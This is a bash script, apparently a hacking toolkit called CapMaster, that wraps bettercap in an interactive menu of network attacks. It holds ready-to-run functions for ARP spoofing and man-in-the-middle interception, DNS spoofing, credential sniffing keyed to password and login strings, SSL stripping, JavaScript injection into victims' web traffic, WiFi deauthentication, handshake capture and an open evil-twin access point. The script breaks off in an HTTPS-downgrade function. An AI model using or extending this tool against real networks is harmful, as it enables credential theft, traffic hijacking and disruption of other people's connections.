#!/bin/bash

# ═══════════════════════════════════════════════════════════════════════════════
#  CapMaster v3.1 - Clean Edition (No HOT/NEW tags)
# ═══════════════════════════════════════════════════════════════════════════════

# ─── Colors ─────────────────────────────────────────────────────────────────────
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
WHITE='\033[1;37m'
BOLD='\033[1m'
DIM='\033[2m'
BLINK='\033[5m'
RESET='\033[0m'
BG_RED='\033[41m'
BG_GREEN='\033[42m'
BG_BLUE='\033[44m'

# ─── Global Variables ─────────────────────────────────────────────────────────
TOOL_NAME="CapMaster"
VERSION="3.1"
IFACE=""
TARGET_IP=""
GATEWAY_IP=""
TARGET_MAC=""
GATEWAY_MAC=""
BETTERCAP_PID=""
NMAP_PID=""
SCAN_INTERRUPTED=false
CAPLET_FILE="/tmp/capmaster_caplet.cap"
LOG_FILE="/tmp/capmaster.log"
TEMP_DIR="/tmp/capmaster_temp"
REPORT_DIR="$HOME/capmaster_reports"
CAPTURE_DIR="$HOME/capmaster_captures"
SCRIPT_DIR="/tmp/capmaster_scripts"
PHISH_DIR="/tmp/capmaster_phishing"
SCREEN_SESSION="capmaster_session"
ATTACK_RUNNING=false
ATTACK_COUNT=0
SESSION_START=$(date +%s)

# ─── Gateway Detection ────────────────────────────────────────────────────────
get_gateway() {
    local iface="${1:-$IFACE}"
    local gw=""

    if [ -n "$iface" ]; then
        gw=$(ip route show dev "$iface" 2>/dev/null | \
             awk '/^default/ {print $3; exit}')
    fi

    if [ -z "$gw" ] && [ -n "$iface" ]; then
        gw=$(ip route show default 2>/dev/null | \
             grep "dev $iface" | \
             awk '{print $3}' | head -1)
    fi

    if [ -z "$gw" ]; then
        gw=$(ip route show default 2>/dev/null | \
             awk 'NR==1 {print $3}')
    fi

    if [ -z "$gw" ] && [ -n "$iface" ]; then
        local hex_gw
        hex_gw=$(awk -v dev="$iface" \
            '$1==dev && $2=="00000000" {print $3; exit}' \
            /proc/net/route 2>/dev/null)
        if [ -n "$hex_gw" ] && [ "$hex_gw" != "00000000" ]; then
            gw=$(printf '%d.%d.%d.%d\n' \
                0x${hex_gw:6:2} \
                0x${hex_gw:4:2} \
                0x${hex_gw:2:2} \
                0x${hex_gw:0:2})
        fi
    fi

    echo "$gw"
}

get_gateway_mac() {
    local gip="${1:-$GATEWAY_IP}"
    local mac=""
    [ -z "$gip" ] && { echo ""; return; }
    ping -c 1 -W 1 "$gip" &>/dev/null
    mac=$(arp -n "$gip" 2>/dev/null | awk '/ether/{print $3}' | head -1)
    if [ -z "$mac" ] || [ "$mac" = "(incomplete)" ]; then
        mac=$(ip neigh show "$gip" 2>/dev/null | \
              awk '/lladdr/{print $5}' | head -1)
    fi
    echo "$mac"
}

# ─── Trap & Cleanup ───────────────────────────────────────────────────────────
cleanup_and_exit() {
    echo ""
    print_warning "CTRL+C detected! Cleaning up..."
    stop_attack
    kill_nmap
    cleanup_temp
    restore_iptables
    echo ""
    print_info "CapMaster terminated."
    echo ""
    exit 0
}

kill_nmap() {
    if [ -n "$NMAP_PID" ]; then
        kill -TERM "$NMAP_PID" 2>/dev/null
        sleep 0.3
        kill -KILL "$NMAP_PID" 2>/dev/null
        NMAP_PID=""
    fi
    pkill -f "nmap" 2>/dev/null
}

stop_attack() {
    if [ "$ATTACK_RUNNING" = true ]; then
        print_warning "Stopping current attack..."
        if [ -n "$BETTERCAP_PID" ]; then
            kill -TERM "$BETTERCAP_PID" 2>/dev/null
            sleep 1
            kill -KILL "$BETTERCAP_PID" 2>/dev/null
        fi
        pkill -f "bettercap" 2>/dev/null
        screen -S "$SCREEN_SESSION" -X quit 2>/dev/null
        tmux kill-session -t capmaster 2>/dev/null
        pkill -f "capmaster_phish" 2>/dev/null
        restore_iptables
        ATTACK_RUNNING=false
        BETTERCAP_PID=""
        print_success "Attack stopped!"
        sleep 1
    fi
}

trap cleanup_and_exit SIGINT SIGTERM

# ─── Utility Functions ────────────────────────────────────────────────────────
print_success() { echo -e "${GREEN}[✔]${RESET} $1"; }
print_error()   { echo -e "${RED}[✘]${RESET} $1"; }
print_warning() { echo -e "${YELLOW}[!]${RESET} $1"; }
print_info()    { echo -e "${CYAN}[i]${RESET} $1"; }
print_attack()  { echo -e "${MAGENTA}[★]${RESET} $1"; }
print_step()    { echo -e "${BLUE}[→]${RESET} $1"; }

press_enter() {
    echo ""
    echo -e "${DIM}Press ${WHITE}[ENTER]${RESET}${DIM} to continue...${RESET}"
    read -r
}

confirm_action() {
    local msg="$1"
    echo -e "${YELLOW}[?]${RESET} $msg ${WHITE}(y/n)${RESET}: "
    read -r confirm
    [[ "$confirm" =~ ^[Yy]$ ]]
}

cleanup_temp() {
    rm -f "$CAPLET_FILE" 2>/dev/null
    rm -rf "$TEMP_DIR" 2>/dev/null
    rm -f /tmp/capmaster_*.cap 2>/dev/null
    rm -f /tmp/arp_spoof_restore.sh 2>/dev/null
}

init_temp() {
    mkdir -p "$TEMP_DIR" "$REPORT_DIR" "$CAPTURE_DIR" "$SCRIPT_DIR" "$PHISH_DIR"
    > "$LOG_FILE"
}

restore_iptables() {
    echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
    iptables -t nat -F 2>/dev/null
    iptables -F FORWARD 2>/dev/null
}

enable_ip_forward() {
    echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
    print_step "IP Forwarding enabled"
}

# ─── Caplet Builder ───────────────────────────────────────────────────────────
write_caplet() {
    local content="$1"
    local clean_content=""
    while IFS= read -r line; do
        if echo "$line" | grep -qE '^set [a-zA-Z._]+ *$'; then
            continue
        fi
        clean_content="${clean_content}${line}"$'\n'
    done <<< "$content"
    printf '%s' "$clean_content" > "$CAPLET_FILE"
}

caplet_set() {
    local key="$1"
    local val="$2"
    [ -n "$val" ] && echo "set $key $val"
}

build_arp_caplet() {
    local extra="$1"
    local cap=""
    [ -n "$TARGET_IP" ] && cap="${cap}set arp.spoof.targets ${TARGET_IP}"$'\n'
    cap="${cap}arp.spoof on"$'\n'
    [ -n "$extra" ] && cap="${cap}${extra}"$'\n'
    echo "$cap"
}

# ─── Run BetterCap ────────────────────────────────────────────────────────────
run_bettercap() {
    local caplet="$1"
    local attack_name="$2"
    local extra_args="${3:-}"

    if [ -z "$IFACE" ]; then
        print_error "No interface selected!"
        press_enter
        return 1
    fi

    if ! command -v bettercap &>/dev/null; then
        print_error "bettercap not found! Install: apt-get install bettercap"
        press_enter
        return 1
    fi

    ATTACK_RUNNING=true
    ATTACK_COUNT=$((ATTACK_COUNT + 1))

    trap 'stop_attack; trap cleanup_and_exit SIGINT SIGTERM; return 0' SIGINT

    show_attack_running "$attack_name" "Starting..."

    bettercap -iface "$IFACE" -caplet "$caplet" $extra_args 2>&1 | tee -a "$LOG_FILE" &
    BETTERCAP_PID=$!

    show_attack_running "$attack_name" "$BETTERCAP_PID"

    wait "$BETTERCAP_PID" 2>/dev/null

    ATTACK_RUNNING=false
    BETTERCAP_PID=""

    trap cleanup_and_exit SIGINT SIGTERM
}

run_bettercap_commands() {
    local commands="$1"
    local attack_name="$2"
    write_caplet "$commands"
    run_bettercap "$CAPLET_FILE" "$attack_name"
}

# ─── Dependency Check ─────────────────────────────────────────────────────────
check_dependencies() {
    clear
    draw_header
    echo -e "\n${BOLD}${CYAN}  Checking Dependencies...${RESET}\n"

    local deps=("bettercap" "ip" "awk" "grep" "sed" "curl" "wget" "screen" "tmux" "nmap" "python3")
    local missing=()

    for dep in "${deps[@]}"; do
        if command -v "$dep" &>/dev/null; then
            echo -e "  ${GREEN}[✔]${RESET} $dep ${DIM}found${RESET}"
        else
            echo -e "  ${RED}[✘]${RESET} $dep ${RED}NOT found${RESET}"
            missing+=("$dep")
        fi
        sleep 0.04
    done

    echo ""

    if [ ${#missing[@]} -gt 0 ]; then
        print_warning "Missing: ${missing[*]}"
        echo ""
        if confirm_action "Try to install missing dependencies?"; then
            install_deps "${missing[@]}"
        fi
    else
        print_success "All dependencies satisfied!"
    fi

    if [ "$EUID" -ne 0 ]; then
        echo ""
        print_error "CapMaster requires ROOT privileges!"
        print_info "Please run: sudo $0"
        exit 1
    fi

    print_success "Running as root - OK"
    sleep 1
}

install_deps() {
    local pkgs=("$@")
    print_step "Installing: ${pkgs[*]}"
    if command -v apt-get &>/dev/null; then
        apt-get update -qq 2>/dev/null
        apt-get install -y "${pkgs[@]}" 2>/dev/null
    elif command -v pacman &>/dev/null; then
        pacman -S --noconfirm "${pkgs[@]}" 2>/dev/null
    elif command -v yum &>/dev/null; then
        yum install -y "${pkgs[@]}" 2>/dev/null
    else
        print_error "Package manager not found!"
    fi
}

# ─── Interface Selection ──────────────────────────────────────────────────────
select_interface() {
    clear
    draw_header
    echo -e "\n${BOLD}${CYAN}  Available Network Interfaces${RESET}\n"

    echo -e "  ${DIM}──────────────────────────────────────────────────────${RESET}"
    printf "  ${BOLD}%-5s %-15s %-20s %-15s${RESET}\n" "No." "Interface" "MAC Address" "Status"
    echo -e "  ${DIM}──────────────────────────────────────────────────────${RESET}"

    local ifaces=()
    local i=1

    while IFS= read -r iface; do
        local mac
        mac=$(cat /sys/class/net/"$iface"/address 2>/dev/null || echo "N/A")
        local status
        status=$(cat /sys/class/net/"$iface"/operstate 2>/dev/null || echo "unknown")

        local status_color
        case "$status" in
            up)   status_color="${GREEN}up${RESET}" ;;
            down) status_color="${RED}down${RESET}" ;;
            *)    status_color="${YELLOW}$status${RESET}" ;;
        esac

        printf "  ${WHITE}%-5s${RESET} ${CYAN}%-15s${RESET} ${DIM}%-20s${RESET} " "$i" "$iface" "$mac"
        echo -e "$status_color"
        ifaces+=("$iface")
        ((i++))
    done < <(ip link show | grep -E "^[0-9]" | awk -F': ' '{print $2}' | grep -v lo)

    echo -e "  ${DIM}──────────────────────────────────────────────────────${RESET}"
    echo ""
    echo -e "  ${YELLOW}[0]${RESET} Enter interface manually"
    echo ""
    echo -n -e "  ${BOLD}Select interface [1-$((i-1))/0]: ${RESET}"
    read -r choice

    if [ "$choice" -eq 0 ] 2>/dev/null; then
        echo -n -e "  ${BOLD}Enter interface name: ${RESET}"
        read -r IFACE
    elif [ "$choice" -ge 1 ] && [ "$choice" -lt "$i" ] 2>/dev/null; then
        IFACE="${ifaces[$((choice-1))]}"
    else
        print_error "Invalid selection!"
        sleep 1
        select_interface
        return
    fi

    if [ -z "$IFACE" ]; then
        print_error "No interface selected!"
        sleep 1
        select_interface
        return
    fi

    GATEWAY_IP=$(get_gateway "$IFACE")
    GATEWAY_MAC=$(get_gateway_mac "$GATEWAY_IP")

    print_success "Interface selected: ${CYAN}$IFACE${RESET}"

    if [ -n "$GATEWAY_IP" ]; then
        print_info "Gateway: ${YELLOW}$GATEWAY_IP${RESET} ${DIM}(${GATEWAY_MAC:-resolving...})${RESET}"
    else
        print_warning "Gateway not detected for $IFACE"
        print_info "You can set it manually in Settings → Set Gateway Manually"
    fi

    sleep 1
}

# ─── Network Scanner ──────────────────────────────────────────────────────────
scan_network() {
    clear
    draw_header
    echo -e "\n${BOLD}${CYAN}  Network Scanner${RESET}\n"

    if [ -z "$IFACE" ]; then
        print_error "No interface selected! Please select interface first."
        press_enter
        return
    fi

    local ip_range
    ip_range=$(ip -o -f inet addr show "$IFACE" 2>/dev/null | awk '{print $4}')

    if [ -z "$ip_range" ]; then
        print_error "Could not determine IP range for $IFACE"
        press_enter
        return
    fi

    print_step "Scanning network: ${CYAN}$ip_range${RESET} on ${CYAN}$IFACE${RESET}"
    echo -e "  ${DIM}Press CTRL+C to cancel scan and return to menu...${RESET}\n"

    SCAN_INTERRUPTED=false
    local scan_ctrlc_handler
    scan_ctrlc_handler() {
        echo ""
        print_warning "Scan cancelled by user!"
        SCAN_INTERRUPTED=true
        kill_nmap
        trap cleanup_and_exit SIGINT SIGTERM
    }
    trap scan_ctrlc_handler SIGINT

    echo -e "  ${DIM}──────────────────────────────────────────────────────────────${RESET}"
    printf "  ${BOLD}%-5s %-18s %-20s %-20s${RESET}\n" "No." "IP Address" "MAC Address" "Hostname"
    echo -e "  ${DIM}──────────────────────────────────────────────────────────────${RESET}"

    local hosts=()
    local macs=()
    local i=1
    local nmap_output_file="$TEMP_DIR/nmap_scan_$$.txt"

    if command -v nmap &>/dev/null; then
        nmap -sn "$ip_range" -oG "$nmap_output_file" 2>/dev/null &
        NMAP_PID=$!

        wait "$NMAP_PID" 2>/dev/null
        local nmap_exit=$?
        NMAP_PID=""

        if [ "$SCAN_INTERRUPTED" = true ]; then
            rm -f "$nmap_output_file"
            trap cleanup_and_exit SIGINT SIGTERM
            sleep 1
            return
        fi

        if [ -f "$nmap_output_file" ] && [ $nmap_exit -eq 0 ]; then
            while IFS= read -r line; do
                if echo "$line" | grep -q "Status: Up"; then
                    local host_ip
                    host_ip=$(echo "$line" | grep -oP '(?<=Host: )\d+\.\d+\.\d+\.\d+')
                    local host_name
                    host_name=$(echo "$line" | grep -oP '(?<=Host: \d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3} \().*(?=\))')

                    local host_mac=""
                    if [ -n "$host_ip" ]; then
                        ping -c 1 -W 1 "$host_ip" &>/dev/null
                        host_mac=$(arp -n "$host_ip" 2>/dev/null | \
                                   awk '/ether/{print $3}' | head -1)
                        [ -z "$host_mac" ] && \
                            host_mac=$(ip neigh show "$host_ip" 2>/dev/null | \
                                       awk '/lladdr/{print $5}' | head -1)
                    fi

                    if [ -n "$host_ip" ]; then
                        printf "  ${WHITE}%-5s${RESET} ${GREEN}%-18s${RESET} ${YELLOW}%-20s${RESET} ${CYAN}%-20s${RESET}\n" \
                            "$i" "$host_ip" \
                            "${host_mac:-N/A}" \
                            "${host_name:-Unknown}"
                        hosts+=("$host_ip")
                        macs+=("${host_mac:-N/A}")
                        ((i++))
                    fi
                fi
            done < "$nmap_output_file"
        fi
        rm -f "$nmap_output_file"
    else
        print_error "nmap not found! Using ARP fallback..."
        while IFS= read -r line; do
            local host_ip
            host_ip=$(echo "$line" | awk '{print $1}')
            local host_mac
            host_mac=$(echo "$line" | awk '{print $3}')
            [ "$host_ip" = "Address" ] && continue
            [ -z "$host_ip" ]          && continue
            printf "  ${WHITE}%-5s${RESET} ${GREEN}%-18s${RESET} ${YELLOW}%-20s${RESET} ${CYAN}%-20s${RESET}\n" \
                "$i" "$host_ip" "${host_mac:-N/A}" "Unknown"
            hosts+=("$host_ip")
            macs+=("${host_mac:-N/A}")
            ((i++))
        done < <(arp -n 2>/dev/null | grep -v "incomplete")
    fi

    trap cleanup_and_exit SIGINT SIGTERM

    if [ "$i" -eq 1 ]; then
        print_warning "No hosts found!"
        press_enter
        return
    fi

    echo -e "  ${DIM}──────────────────────────────────────────────────────────────${RESET}"
    echo ""
    print_success "Found $((i-1)) host(s)"
    echo ""
    echo -e "  ${YELLOW}[0]${RESET} Enter IP manually"
    echo -e "  ${YELLOW}[r]${RESET} Rescan"
    echo ""
    echo -n -e "  ${BOLD}Select target [1-$((i-1))/0/r]: ${RESET}"
    read -r choice

    if [ "$choice" = "r" ]; then
        scan_network
        return
    elif [ "$choice" -eq 0 ] 2>/dev/null; then
        echo -n -e "  ${BOLD}Enter target IP: ${RESET}"
        read -r TARGET_IP
        echo -n -e "  ${BOLD}Enter target MAC (optional): ${RESET}"
        read -r TARGET_MAC
    elif [ "$choice" -ge 1 ] && [ "$choice" -lt "$i" ] 2>/dev/null; then
        TARGET_IP="${hosts[$((choice-1))]}"
        TARGET_MAC="${macs[$((choice-1))]}"
    else
        print_error "Invalid selection!"
        sleep 1
        scan_network
        return
    fi

    GATEWAY_IP=$(get_gateway "$IFACE")
    GATEWAY_MAC=$(get_gateway_mac "$GATEWAY_IP")

    print_success "Target:  ${CYAN}$TARGET_IP${RESET} ${DIM}($TARGET_MAC)${RESET}"
    print_success "Gateway: ${CYAN}$GATEWAY_IP${RESET} ${DIM}($GATEWAY_MAC)${RESET}"
    sleep 2
}

# ─── Draw Functions ───────────────────────────────────────────────────────────
draw_header() {
    local rt=$(( $(date +%s) - SESSION_START ))
    local h=$(( rt/3600 ))
    local m=$(( (rt%3600)/60 ))
    local s=$(( rt%60 ))

    echo -e "${CYAN}"
    echo '   ██████╗ █████╗ ██████╗ ███╗   ███╗ █████╗ ███████╗████████╗███████╗██████╗ '
    echo '  ██╔════╝██╔══██╗██╔══██╗████╗ ████║██╔══██╗██╔════╝╚══██╔══╝██╔════╝██╔══██╗'
    echo '  ██║     ███████║██████╔╝██╔████╔██║███████║███████╗   ██║   █████╗  ██████╔╝'
    echo '  ██║     ██╔══██║██╔═══╝ ██║╚██╔╝██║██╔══██║╚════██║   ██║   ██╔══╝  ██╔══██╗'
    echo '  ╚██████╗██║  ██║██║     ██║ ╚═╝ ██║██║  ██║███████║   ██║   ███████╗██║  ██║'
    echo '   ╚═════╝╚═╝  ╚═╝╚═╝     ╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝'
    echo -e "${RESET}"
    echo -e "  ${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
    printf "  ${DIM}v${VERSION} | Runtime: ${WHITE}%02d:%02d:%02d${RESET}${DIM} | Attacks: ${RED}%d${RESET}${DIM} | For Educational Purposes Only${RESET}\n" \
        "$h" "$m" "$s" "$ATTACK_COUNT"
    echo -e "  ${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
    echo ""

    local iface_s="${RED}Not Set${RESET}"
    local target_s="${RED}Not Set${RESET}"
    local gw_s="${RED}Not Set${RESET}"

    [ -n "$IFACE" ]      && iface_s="${GREEN}$IFACE${RESET}"
    [ -n "$TARGET_IP" ]  && target_s="${GREEN}$TARGET_IP${RESET}"
    [ -n "$GATEWAY_IP" ] && gw_s="${GREEN}$GATEWAY_IP${RESET}"

    echo -e "  ${DIM}Interface:${RESET} $iface_s  ${DIM}|  Target:${RESET} $target_s  ${DIM}|  Gateway:${RESET} $gw_s"
    echo -e "  ${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
    echo ""
}

draw_menu_item() {
    local num="$1"
    local title="$2"
    local desc="$3"
    local color="${4:-$WHITE}"
    # ── tag parameter removed / ignored ──────────────────────────
    printf "  ${BOLD}${YELLOW}[%-2s]${RESET} ${color}%-30s${RESET} ${DIM}%s${RESET}\n" \
        "$num" "$title" "$desc"
}

draw_section() {
    local title="$1"
    local color="${2:-$CYAN}"
    echo ""
    echo -e "  ${color}${BOLD}▌ $title${RESET}"
    echo -e "  ${DIM}  ─────────────────────────────────────────────────────${RESET}"
}

# ─── Running Attack Display ───────────────────────────────────────────────────
show_attack_running() {
    local attack_name="$1"
    local pid="$2"
    clear
    draw_header
    echo ""
    echo -e "  ${BG_GREEN}${WHITE}${BOLD}  ★ ATTACK RUNNING: $attack_name  ${RESET}"
    echo ""
    echo -e "  ${GREEN}${BOLD}Status:${RESET} ${BLINK}${GREEN}● ACTIVE${RESET}"
    echo -e "  ${CYAN}PID:${RESET}       $pid"
    echo -e "  ${CYAN}Interface:${RESET} $IFACE"
    [ -n "$TARGET_IP" ]  && echo -e "  ${CYAN}Target:${RESET}    $TARGET_IP"
    [ -n "$GATEWAY_IP" ] && echo -e "  ${CYAN}Gateway:${RESET}   $GATEWAY_IP"
    echo -e "  ${CYAN}Log:${RESET}       $LOG_FILE"
    echo ""
    echo -e "  ${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
    echo -e "  ${RED}${BOLD}  Press CTRL+C to STOP the attack and return to menu${RESET}"
    echo -e "  ${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
    echo ""
    echo -e "  ${BOLD}${CYAN}Live Output:${RESET}"
    echo -e "  ${DIM}──────────────────────────────────────────────────────────${RESET}"
}

# ═══════════════════════════════════════════════════════════════════════════════
#  ATTACKS
# ═══════════════════════════════════════════════════════════════════════════════

attack_arp_spoof() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ ARP Spoofing / MITM Attack${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    print_info "Target: ${TARGET_IP:-ALL HOSTS}"
    print_info "Gateway: ${GATEWAY_IP:-Auto-detect}"
    echo ""
    echo -e "  ${YELLOW}[1]${RESET} Full MITM (Bidirectional)"
    echo -e "  ${YELLOW}[2]${RESET} One-way ARP Spoof"
    echo -e "  ${YELLOW}[3]${RESET} ARP Spoof + Sniff"
    echo ""
    echo -n -e "  ${BOLD}Select [1-3]: ${RESET}"
    read -r c
    enable_ip_forward
    case "$c" in
        1)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "net.probe on"; } > "$CAPLET_FILE" ;;
        2)
            if [ -z "$TARGET_IP" ]; then
                print_error "One-way spoof requires a specific target!"
                restore_iptables; press_enter; return
            fi
            { echo "set arp.spoof.targets $TARGET_IP"
              echo "set arp.spoof.fullduplex false"
              echo "arp.spoof on"; } > "$CAPLET_FILE" ;;
        3)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "net.sniff on"
              echo "set net.sniff.verbose true"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid choice!"; restore_iptables; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "ARP Spoof"
    restore_iptables; press_enter
}

attack_dns_spoof() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ DNS Spoofing Attack${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -n -e "  ${BOLD}Domain to spoof (* for all): ${RESET}"; read -r dns_domain
    echo -n -e "  ${BOLD}Redirect to IP: ${RESET}";              read -r dns_ip
    if [ -z "$dns_domain" ] || [ -z "$dns_ip" ]; then
        print_error "Domain and IP are required!"; press_enter; return
    fi
    enable_ip_forward
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"
      echo "set dns.spoof.domains $dns_domain"
      echo "set dns.spoof.address $dns_ip"
      echo "set dns.spoof.all true"
      echo "dns.spoof on"; } > "$CAPLET_FILE"
    run_bettercap "$CAPLET_FILE" "DNS Spoofing"
    restore_iptables; press_enter
}

attack_sniffer() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ Network Packet Sniffer${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -e "  ${YELLOW}[1]${RESET} Passive Sniff"
    echo -e "  ${YELLOW}[2]${RESET} Active Sniff (ARP Spoof)"
    echo -e "  ${YELLOW}[3]${RESET} Credential Sniff"
    echo -e "  ${YELLOW}[4]${RESET} Protocol Filter"
    echo ""
    echo -n -e "  ${BOLD}Select [1-4]: ${RESET}"; read -r c
    local out="$CAPTURE_DIR/sniff_$(date +%Y%m%d_%H%M%S).pcap"
    case "$c" in
        1)
            { echo "set net.sniff.verbose true"
              echo "set net.sniff.output $out"
              echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        2)
            enable_ip_forward
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set net.sniff.verbose true"
              echo "set net.sniff.output $out"; echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        3)
            enable_ip_forward
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set net.sniff.verbose true"
              echo "set net.sniff.regexp .*password.*|.*passwd.*|.*login.*|.*user.*"
              echo "set net.sniff.output $out"; echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        4)
            echo -n -e "  ${BOLD}Enter filter (e.g., tcp port 80): ${RESET}"; read -r proto_filter
            [ -z "$proto_filter" ] && { print_error "Filter required!"; press_enter; return; }
            { echo "set net.sniff.filter $proto_filter"
              echo "set net.sniff.verbose true"; echo "net.sniff on"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid!"; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "Sniffer"
    restore_iptables
    [ -f "$out" ] && print_success "Capture: $out"
    press_enter
}

attack_http_proxy() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ HTTP Proxy & SSL Strip${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    echo -e "  ${YELLOW}[1]${RESET} HTTP Transparent Proxy"
    echo -e "  ${YELLOW}[2]${RESET} HTTPS SSL Strip"
    echo -e "  ${YELLOW}[3]${RESET} JS Injection"
    echo -e "  ${YELLOW}[4]${RESET} Custom Script"
    echo ""
    echo -n -e "  ${BOLD}Select [1-4]: ${RESET}"; read -r c
    enable_ip_forward
    case "$c" in
        1)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "http.proxy on"; } > "$CAPLET_FILE" ;;
        2)
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set https.proxy.sslstrip true"
              echo "https.proxy on"; echo "http.proxy on"; } > "$CAPLET_FILE" ;;
        3)
            echo -n -e "  ${BOLD}JavaScript to inject: ${RESET}"; read -r js_code
            [ -z "$js_code" ] && js_code="alert('CapMaster MITM Active');"
            local js_file="$TEMP_DIR/inject.js"
            echo "$js_code" > "$js_file"
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set http.proxy.script $js_file"
              echo "http.proxy on"; } > "$CAPLET_FILE" ;;
        4)
            echo -n -e "  ${BOLD}Path to script: ${RESET}"; read -r script_path
            if [ ! -f "$script_path" ]; then
                print_error "File not found!"; restore_iptables; press_enter; return
            fi
            { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
              echo "arp.spoof on"; echo "set http.proxy.script $script_path"
              echo "http.proxy on"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid!"; restore_iptables; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "HTTP Proxy"
    restore_iptables; press_enter
}

attack_wifi() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ WiFi Attacks${RESET}\n"
    echo -e "  ${YELLOW}[1]${RESET} WiFi Reconnaissance"
    echo -e "  ${YELLOW}[2]${RESET} Deauthentication"
    echo -e "  ${YELLOW}[3]${RESET} Probe Monitor"
    echo -e "  ${YELLOW}[4]${RESET} Handshake Capture"
    echo -e "  ${YELLOW}[5]${RESET} Evil Twin AP"
    echo ""
    echo -n -e "  ${BOLD}Select [1-5]: ${RESET}"; read -r c
    case "$c" in
        1)
            { echo "set wifi.interface $IFACE"; echo "wifi.recon on"
              echo "ticker on"; printf "set ticker.commands 'wifi.show'\n"; } > "$CAPLET_FILE" ;;
        2)
            echo -n -e "  ${BOLD}BSSID (or empty=all): ${RESET}"; read -r bssid
            { echo "set wifi.interface $IFACE"; echo "wifi.recon on"
              if [ -n "$bssid" ]; then echo "wifi.deauth $bssid"
              else echo "wifi.deauth ff:ff:ff:ff:ff:ff"; fi; } > "$CAPLET_FILE" ;;
        3)
            { echo "set wifi.interface $IFACE"
              echo "set wifi.show.manufacturer true"
              echo "wifi.recon on"; echo "events.stream on"; } > "$CAPLET_FILE" ;;
        4)
            echo -n -e "  ${BOLD}Target BSSID: ${RESET}"; read -r bssid
            [ -z "$bssid" ] && { print_error "BSSID required!"; press_enter; return; }
            local cap_file="$CAPTURE_DIR/handshake_$(date +%Y%m%d_%H%M%S).pcap"
            { echo "set wifi.interface $IFACE"
              echo "set net.sniff.output $cap_file"
              echo "net.sniff on"; echo "wifi.recon on"
              echo "wifi.deauth $bssid"; } > "$CAPLET_FILE"
            run_bettercap "$CAPLET_FILE" "Handshake Capture"
            [ -f "$cap_file" ] && print_success "Saved: $cap_file"
            press_enter; return ;;
        5)
            echo -n -e "  ${BOLD}SSID for Rogue AP: ${RESET}"; read -r evil_ssid
            [ -z "$evil_ssid" ] && { print_error "SSID required!"; press_enter; return; }
            echo -n -e "  ${BOLD}Channel [6]: ${RESET}"; read -r ap_ch
            [ -z "$ap_ch" ] && ap_ch="6"
            { echo "set wifi.interface $IFACE"
              echo "set wifi.ap.ssid $evil_ssid"
              echo "set wifi.ap.channel $ap_ch"
              echo "set wifi.ap.encryption false"
              echo "wifi.ap on"; } > "$CAPLET_FILE" ;;
        *) print_error "Invalid!"; press_enter; return ;;
    esac
    run_bettercap "$CAPLET_FILE" "WiFi Attack"; press_enter
}

attack_https_downgrade() {
    clear; draw_header
    echo -e "\n  ${BOLD}${MAGENTA}▌ HTTPS Downgrade Attack${RESET}\n"
    [ -z "$IFACE" ] && { print_error "Interface not selected!"; press_enter; return; }
    print_info "Force HTTPS connections to HTTP"
    print_warning "Modern HSTS sites may resist this"
    enable_ip_forward
    { [ -n "$TARGET_IP" ] && echo "set arp.spoof.targets $TARGET_IP"
      echo "arp.spoof on"; echo "set https.proxy.sslstrip true"
      echo "https.proxy on"; echo "http.proxy on"
      echo "set net.sniff.verbose true"; echo "net.sniff on"; } > "$CAPLET_FILE"
